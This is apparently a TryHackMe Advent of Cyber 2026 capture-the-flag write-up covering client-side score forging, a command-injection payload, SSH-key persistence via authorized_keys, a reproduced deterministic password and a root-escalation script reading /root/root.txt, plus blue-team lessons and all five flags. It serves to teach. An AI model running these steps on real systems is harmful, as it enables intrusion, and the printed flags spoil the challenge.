---
title: "SQ1: The Unwinnable Game Boot-to-Root Walkthrough"
description: "Follow client-side HMAC and score-validation abuse, command injection, Linux enumeration and privilege escalation in this Cypher Creek SideQuest."
permalink: /side-quests/sq1-the-unwinnable-game/
tags:
  - TryHackMe
  - Advent of Cyber 2026
  - Cypher Creek
  - SideQuest
  - Boot2Root
  - Linux
  - Command Injection
  - Privilege Escalation
  - Web Security
  - SOC
---

# SQ1: The Unwinnable Game Boot-to-Root Walkthrough

## Learning focus

This boot-to-root chain demonstrates why client-side enforcement is insufficient, how command execution created the next foothold and how local enumeration and deterministic credentials led to privileged maintenance access.

> The unwinnable game and the start to SideQuests 2026!

| Challenge Detail | Information |
|---|---|
| Platform | TryHackMe |
| Event | Advent of Cyber 2026 — Cypher Creek |
| Room | SQ1: The Unwinnable Game |
| Category | Boot 2 Root |
| Difficulty | Easy |
| Points | 30 |
| Flags | 5 |
| Status | Completed — 100% |

---

## 1. Introduction

In **SQ1: The Unwinnable Game**, five cybersecurity learners arrive in Cypher Creek and discover a ransom portal that has kept the town's files locked for years.

The portal challenges visitors to beat a game that nobody has ever won.

However, the actual objective is not simply to play the game. It is to investigate the web application, identify security weaknesses, gain access to the underlying Linux machine, and discover who is operating the relay.

This challenge covers a complete attack chain, beginning with a client-side trust vulnerability and ending with root-level access.

The room contains five flags, each representing a different stage of the investigation.

## 2. Objectives

The main objectives were:

- Investigate the ransom portal.
- Understand how the game validates its score.
- Discover the first foothold on the underlying machine.
- Enumerate the relay user's files and application code.
- Discover the operator account credentials.
- Investigate the maintenance process.
- Obtain root access and recover all five flags.

## 3. Lab Environment

| Detail | Information |
|---|---|
| Attacker Environment | TryHackMe AttackBox |
| Target Environment | Linux |
| Web Application Port | 31337/tcp |
| SSH Port | 22/tcp |
| Main Application | Cypher Stream |
| Main Techniques | Web Analysis, Command Injection, Linux Enumeration, Privilege Escalation |

The target IP is assigned dynamically when the TryHackMe machine starts.

For the commands in this write-up, use:

```bash
export TARGET=<TARGET_IP>
```

Replace the placeholder with the IP displayed on your own TryHackMe machine panel.

## 4. Initial Reconnaissance

The first step was identifying the exposed services running on the target.

I performed a full TCP port scan using Nmap:

```bash
nmap -Pn -sC -sV -p- -oN sq1_initial.txt $TARGET
```

The investigation identified two important services:

| Port | Service | Purpose |
|---|---|---|
| 22/tcp | SSH | Remote Linux access |
| 31337/tcp | HTTP | Cypher Creek ransom portal |

The web application became the initial focus because the challenge description explicitly suggested examining the game rather than trying to win it normally.

## 5. Flag 1 — Claim the Prize the Game Always Promised

### 5.1 Investigating the Web Application

I accessed the web portal:

```text
http://TARGET_IP:31337/
```

The page presented a game that appeared impossible to win.

Rather than attempting to defeat the game through normal gameplay, I inspected its client-side JavaScript.

The application referenced these JavaScript files:

```text
/static/sha256.js
/static/game.js
```

I downloaded them for inspection:

```bash
wget http://$TARGET:31337/static/game.js
wget http://$TARGET:31337/static/sha256.js
```

### 5.2 Discovering the Client-Side Secret

While examining `game.js`, I found that the application performed score calculation and signature generation in the browser.

The JavaScript contained a secret:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
```

The application used this value to generate an HMAC signature for the submitted score.

The score submission function followed this general process:

1. Receive the final score.
2. Generate an HMAC using the secret.
3. Submit the score and signature to the server.
4. Receive the server's response.
5. Redirect to the vault if the score is accepted.

The important security problem was that the signing secret was exposed to every visitor through the downloaded JavaScript.

A secret used for server-side trust verification must never be distributed to an untrusted client.

### 5.3 Bypassing the Score Validation

I opened the browser Developer Tools and inspected the game's JavaScript functions.

The application exposed a function named:

```javascript
submitScore()
```

Because the score and HMAC could be generated using client-side code, I could submit an artificially high score.

The following call was used in the browser console:

```javascript
submitScore(9999999999999999)
```

The server accepted the forged score and returned a successful winning response.

The application then redirected to:

```text
/vault
```

The vault revealed the first flag.

### Flag 1

<details>
<summary><strong>Reveal Flag 1</strong></summary>

```text
THM{never_trust_a_client_side_scoreboard}
```

</details>

**Security lesson:**

Client-side validation is not a security boundary. A user can inspect and manipulate JavaScript running in their own browser.

Important authorization and scoring decisions should be verified on the server.

## 6. Flag 2 — Your First Foothold on the Machine

### 6.1 Investigating the File Recovery Feature

After accessing the vault, I discovered a file recovery feature.

The application requested a household name to recover the corresponding files from the Cypher Stream.

The recovery functionality accepted user-controlled input through a parameter named:

```text
household
```

Further investigation showed that the application passed this input into a shell-based recovery process.

This created a potential OS command injection vulnerability.

### 6.2 Testing Command Injection

I tested whether the household input was being interpreted as shell input.

A basic test payload was:

```text
creekside_inn; id
```

The semicolon allowed an additional Linux command to execute after the original recovery operation.

The `id` command returned information about the current execution context.

The result identified the service account:

```text
relay
```

This confirmed command execution on the target as the low-privileged `relay` user.

### 6.3 Establishing Stable Access

The web application's command injection provided the initial foothold.

For a more stable session, an SSH public key can be installed into the relay user's `authorized_keys` file through the vulnerable recovery input.

Generate a dedicated SSH key pair in the AttackBox:

```bash
ssh-keygen -t ed25519 -f relay_key -N ''
```

The public key is available in:

```text
relay_key.pub
```

Within the authorised lab, use the vulnerable recovery form to append your public key to:

```text
/home/relay/.ssh/authorized_keys
```

The SSH directory and file should have restrictive permissions:

```bash
chmod 700 /home/relay/.ssh
chmod 600 /home/relay/.ssh/authorized_keys
```

When the key has been installed successfully, connect using:

```bash
ssh -i relay_key relay@$TARGET
```

Use proper form URL encoding when sending command-injection payloads through an HTTP request. Characters such as `&` and `+` can otherwise be interpreted incorrectly.

### 6.4 Retrieving the Relay User Flag

Once command execution or SSH access as `relay` was established, I inspected the user's home directory.

```bash
whoami
id
ls -la ~
cat ~/user.txt
```

The user flag was recovered.

### Flag 2

<details>
<summary><strong>Reveal Flag 2</strong></summary>

```text
THM{the_stream_gives_up_its_files}
```

</details>

**Security lesson:**

Passing untrusted user input directly to a shell can lead to command injection and remote command execution.

Applications should avoid shell-based command construction and use safe argument handling, strict input validation, and least-privilege execution.

## 7. Flag 3 — The Relay Left Notes to Itself

### 7.1 Local Enumeration

After establishing access as `relay`, the next step was to enumerate the machine.

I began by inspecting the home directory and command history:

```bash
whoami
pwd
id
ls -la
cat ~/.bash_history
```

The challenge's clue suggested looking for notes left behind by the relay account.

I then inspected the Cypher Stream application directory:

```bash
ls -la /opt/cypher-stream/
```

The directory contained application files and supporting scripts.

One particularly interesting file was:

```text
flag_enum.txt
```

### 7.2 Recovering the Third Flag

I read the file:

```bash
cat /opt/cypher-stream/flag_enum.txt
```

The contents revealed the third flag.

### Flag 3

<details>
<summary><strong>Reveal Flag 3</strong></summary>

```text
THM{the_key_was_hiding_in_the_comments}
```

</details>

The application directory also contained another important file:

```text
keygen.py
```

This script became the key to the next stage.

**Security lesson:**

Developer notes, comments, configuration files, shell history, and leftover application files can reveal important information about how a system operates.

Sensitive information should never be stored in source-code comments or exposed through application directories.

## 8. Flag 4 — The Same Recipe, Every Time

### 8.1 Investigating keygen.py

Inside `/opt/cypher-stream/`, I examined the password-generation script:

```bash
cat /opt/cypher-stream/keygen.py
```

The script was designed to generate a password for the `operator` account.

The important weakness was that the password-generation process was deterministic.

Instead of generating a new unpredictable password, the script used the machine hostname and a hardcoded rotation salt.

The relevant algorithm followed this structure:

```python
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"

def operator_password():
    hostname = socket.gethostname()

    digest = hashlib.sha256(
        (hostname + ROTATION_SALT).encode()
    ).hexdigest()

    return digest[:16]
```

The password was derived from:

```text
SHA256(hostname + fixed salt)
```

Only the first 16 hexadecimal characters were used.

Because the inputs were predictable and the script was accessible, the password could be reproduced.

### 8.2 Generating the Operator Password

I ran the provided script:

```bash
cd /opt/cypher-stream
python3 keygen.py
```

The script generated the operator password.

One documented instance of this challenge produced:

```text
88986b5ea2e6d9c5
```

The value should be generated on the active target rather than assumed to be identical across different instances.

### 8.3 Switching to the Operator Account

I used the generated password to switch accounts:

```bash
su operator
```

After successfully switching, I verified the current user:

```bash
whoami
```

Expected account:

```text
operator
```

I then inspected the operator's home directory:

```bash
cd /home/operator
ls -la
```

The directory contained the operator flag and a maintenance directory.

I retrieved the fourth flag:

```bash
cat /home/operator/operator.txt
```

### Flag 4

<details>
<summary><strong>Reveal Flag 4</strong></summary>

```text
THM{same_recipe_every_time}
```

</details>

**Security lesson:**

A password generated from predictable values is not a secure password-generation mechanism.

Password generation should use cryptographically secure randomness, and secrets must never depend on publicly discoverable values or hardcoded source-code information.

## 9. Flag 5 — Who Really Runs the Relay?

### 9.1 Investigating the Maintenance Directory

After gaining access to the `operator` account, I inspected its home directory:

```bash
ls -la /home/operator/
```

The directory contained:

```text
README
maintenance/
operator.txt
```

I read the README:

```bash
cat /home/operator/README
```

The notes explained that the operator account did not have normal sudo access.

However, tasks requiring root privileges could be placed into the maintenance directory and would be processed automatically.

This raised an important question:

**Which process was executing files from that directory, and under which user account?**

### 9.2 Inspecting the Privileged Maintenance Runner

I inspected the running processes:

```bash
ps aux | grep relay-maintenance-runner
```

The investigation identified:

```text
/opt/cypher-stream/relay-maintenance-runner.py
```

I then examined the script:

```bash
cat /opt/cypher-stream/relay-maintenance-runner.py
```

The runner operated with root privileges.

Its logic was designed to:

1. Inspect `/home/operator/maintenance/`.
2. Find regular files owned by the `operator` account.
3. Execute the selected files using Bash.
4. Remove processed files.

The critical security weakness was that a low-privileged account could write files into a directory consumed by a root-running process.

This created a path from `operator` to root.

### 9.3 Exploiting the Maintenance Runner

From the operator account, I created a maintenance task that copied the root flag into a temporary location with readable permissions.

Create the script:

```bash
cat > /home/operator/maintenance/read-root-flag.sh <<'EOF'
#!/bin/bash
cat /root/root.txt > /tmp/sq1-root.txt
chmod 644 /tmp/sq1-root.txt
EOF
```

Make it executable:

```bash
chmod +x /home/operator/maintenance/read-root-flag.sh
```

The root-owned maintenance runner periodically processes eligible scripts in the directory.

After allowing the runner to process the task, I retrieved the copied flag:

```bash
cat /tmp/sq1-root.txt
```

The final flag was recovered.

### Flag 5

<details>
<summary><strong>Reveal Flag 5</strong></summary>

```text
THM{the_yeti_trusted_too_soon}
```

</details>

**Security lesson:**

A privileged process must never execute arbitrary scripts from a directory writable by an untrusted or lower-privileged account.

Privileged automation needs strict validation, restrictive permissions, and a carefully controlled execution mechanism.

## 10. All Five Flags

<details>
<summary><strong>Show all five accepted flags</strong></summary>

| Flag | Challenge objective | Answer |
|---|---|---|
| 1 | Claim the prize | `THM{never_trust_a_client_side_scoreboard}` |
| 2 | First foothold | `THM{the_stream_gives_up_its_files}` |
| 3 | Relay's notes | `THM{the_key_was_hiding_in_the_comments}` |
| 4 | Same recipe | `THM{same_recipe_every_time}` |
| 5 | Who runs the relay | `THM{the_yeti_trusted_too_soon}` |

**Result:** All five flags accepted. Room completed — 100%.

</details>

## 11. Complete Attack Chain

The investigation can be summarised as follows:

```text
Initial Reconnaissance
        |
        v
Discover SSH and Web Portal
        |
        v
Inspect Client-Side JavaScript
        |
        v
Find Exposed HMAC Secret
        |
        v
Forge Winning Score
        |
        v
Access /vault
        |
        v
Exploit File Recovery Input
        |
        v
Command Execution as relay
        |
        v
Enumerate /opt/cypher-stream/
        |
        v
Find flag_enum.txt
        |
        v
Inspect keygen.py
        |
        v
Reproduce operator Password
        |
        v
Switch to operator
        |
        v
Investigate Maintenance Runner
        |
        v
Exploit Operator-Writable Task Directory
        |
        v
Root Access
        |
        v
Recover Root Flag
```

## 12. Vulnerability Summary

| Vulnerability | Location | Impact | Recommended Mitigation |
|---|---|---|---|
| Client-side trust and exposed HMAC secret | Game JavaScript | Forged winning score | Perform authoritative validation server-side and never expose signing secrets |
| OS command injection | File recovery input | Command execution as relay | Avoid shell command construction and strictly validate input |
| Exposed application notes | Application files | Information disclosure | Restrict access to sensitive application files |
| Deterministic password generation | `keygen.py` | Predictable operator credentials | Use cryptographically secure random password generation |
| Unsafe privileged task execution | Maintenance directory and root runner | Privilege escalation to root | Restrict task directories and validate all privileged operations |

## 13. What I Learned

This challenge helped me understand several important security concepts:

### Web Application Security

- Client-side code can be inspected and manipulated.
- HMAC signatures are only trustworthy when signing secrets are protected.
- Application features can expose underlying operating-system functionality.
- User-controlled input must never be blindly passed to shell commands.

### Linux Security

- Linux enumeration is essential after gaining an initial foothold.
- Shell history and application directories can expose valuable investigation clues.
- Password-generation mechanisms should be reviewed for predictable inputs.
- File ownership and permissions are critical to system security.

### Privilege Escalation

- A privileged process can introduce serious security risks when it trusts files from a lower-privileged account.
- Automated maintenance workflows require strict security boundaries.
- Root-level tasks should never blindly execute arbitrary user-controlled scripts.

## 14. SOC Analyst / Blue Team Relevance

This challenge connects directly with defensive security operations.

A SOC analyst investigating a compromised Linux web server should understand how an attacker might move through the following stages:

| Attack Stage | Defensive Investigation |
|---|---|
| Web application manipulation | Review application logs and suspicious requests |
| Command injection | Investigate unexpected child processes and shell execution |
| Initial foothold | Review account access and SSH authentication records |
| Local enumeration | Monitor access to sensitive files and application directories |
| Credential discovery | Investigate unusual account switching |
| Privilege escalation | Review root-owned processes and unexpected maintenance scripts |

### Practical Detection Opportunities

Possible defensive monitoring areas include:

- Unexpected processes launched by web application services.
- Shell execution from application workers.
- Unusual writes to SSH `authorized_keys` files.
- Repeated or unexpected account switching.
- Access to sensitive application source files.
- Scripts appearing in privileged task directories.
- Unexpected file ownership or permission changes.

### Recommended Defensive Controls

- Keep signing secrets on the server.
- Validate security-critical decisions on the server.
- Avoid shell execution with unsanitised user input.
- Use secure random password generation.
- Restrict application directories and sensitive files.
- Implement least privilege for web application accounts.
- Use tightly controlled mechanisms for privileged automation.
- Monitor privileged process activity and file changes.

The main takeaway is that security failures often occur when one component trusts another component without independently validating its actions.

## 15. Evidence and Screenshots

Add your actual TryHackMe and AttackBox screenshots to strengthen this writeup.

Suggested evidence:

- [ ] Initial Nmap scan.
- [ ] `game.js` showing the exposed client-side signing secret.
- [ ] Browser console showing the successful score submission.
- [ ] Vault access.
- [ ] File recovery input and command execution evidence.
- [ ] Relay user identification.
- [ ] `/opt/cypher-stream/` enumeration.
- [ ] `flag_enum.txt` discovery.
- [ ] `keygen.py` inspection.
- [ ] Successful switch to the operator account.
- [ ] Maintenance runner inspection.
- [ ] Root flag retrieval.
- [ ] TryHackMe completion page showing 100%.

Do not publish private SSH keys, unrelated credentials, or sensitive information from your local machine.

## 16. Conclusion

**SQ1: The Unwinnable Game** was a complete boot-to-root challenge that demonstrated how multiple small security weaknesses can combine into a full system compromise.

The investigation started with a client-side scoring vulnerability and progressed through command injection, Linux enumeration, predictable credentials, and an unsafe privileged maintenance workflow.

The most important lesson was that trust boundaries must be enforced correctly at every layer.

A web application should not trust its client, a shell should not execute unvalidated input, and a root process should not execute arbitrary scripts supplied by a lower-privileged user.

**Challenge completed successfully — 5/5 flags, 100%.**

---

## References

- [TryHackMe — SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)
- [TryHackMe Advent of Cyber 2026](https://tryhackme.com/adventofcyber26)
- [My TryHackMe Profile](https://tryhackme.com/p/ArpitKumar28)
- [My GitHub Profile](https://github.com/arpitkumar28)
- [Advent of Cyber 2026 Repository](https://github.com/arpitkumar28/Advent-of-Cyber-2026)

---

*Part of my hands-on cybersecurity learning journey, documenting practical labs and developing skills toward a SOC Analyst L1 / Blue Team career.*

---

## Related write-ups

[Cypher Creek SideQuest index](../../index.md) · [Day 24 final showdown](../../day-24/index.md) · [Next SideQuest: SQ2](../sq2-box-office/index.md)
